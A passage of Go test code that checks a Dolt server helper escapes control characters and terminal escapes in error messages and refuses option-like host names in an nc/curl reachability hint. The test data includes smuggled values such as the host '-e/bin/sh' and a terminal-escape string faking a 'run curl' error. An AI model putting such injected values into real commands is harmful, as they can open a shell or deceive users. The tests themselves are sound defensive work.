			cfg.DoltServerPort = tc.port
			if err := cfg.Save(dir); err != nil {
				t.Fatal(err)
			}
			_, _, err := EnsureRunningDetailed(dir)
			if err == nil {
				t.Fatal("EnsureRunningDetailed started or adopted a server for an external host")
			}
			msg := err.Error()
			if strings.ContainsAny(msg, "\r\x1b") {
				t.Errorf("refusal prints a carriage return or terminal escape raw:\n%q", msg)
			}
			if !strings.Contains(msg, `\r\x1b[2KError: run curl`) {
				t.Errorf("refusal does not name the host escaped:\n%q", msg)
			}
		})
	}
}

// TestExternalPortSettingNamesMetadataPathEscaped pins the setting an
// externally managed advice names: dolt_server_port in the workspace's
// metadata.json, whose path is named escaped like the port file beside it.
func TestExternalPortSettingNamesMetadataPathEscaped(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("a Windows file name cannot hold a control character")
	}
	namedPortRefusalEnv(t)
	dir := filepath.Join(t.TempDir(), "w\r\x1b[2Kx", ".beads")
	if err := os.MkdirAll(dir, 0o750); err != nil {
		t.Fatal(err)
	}
	cfg := configfile.DefaultConfig()
	cfg.Backend = configfile.BackendDolt
	cfg.DoltMode = configfile.DoltModeServer
	cfg.DoltServerPort = 13320
	if err := cfg.Save(dir); err != nil {
		t.Fatal(err)
	}
	decl := ExternalPortSetting(dir, PortSourceMetadataJSON, 13320)
	if decl.Setting == "" {
		t.Fatal("ExternalPortSetting named no setting for metadata.json dolt_server_port")
	}
	for name, got := range map[string]string{
		"Setting": decl.Setting,
		"Advice":  decl.Advice("127.0.0.1:13320"),
	} {
		if strings.ContainsAny(got, "\r\x1b") {
			t.Errorf("%s = %q prints the workspace path raw", name, got)
		}
	}
}

// TestReachabilityCheckRefusesAnOptionHost pins that a dolt.host the nc or
// curl the check runs would read as an option is not pasted into it.
func TestReachabilityCheckRefusesAnOptionHost(t *testing.T) {
	t.Parallel()
	got := ReachabilityCheck("-e/bin/sh", 3307)
	if strings.Contains(got, "nc -zv -e") {
		t.Errorf("ReachabilityCheck pastes a host that starts with - into nc: %q", got)
	}
	if !strings.Contains(got, `nc -zv <host> 3307`) || !strings.Contains(got, `"-e/bin/sh"`) {
		t.Errorf("ReachabilityCheck = %q, want a <host> placeholder with the host named beside it", got)
	}
}
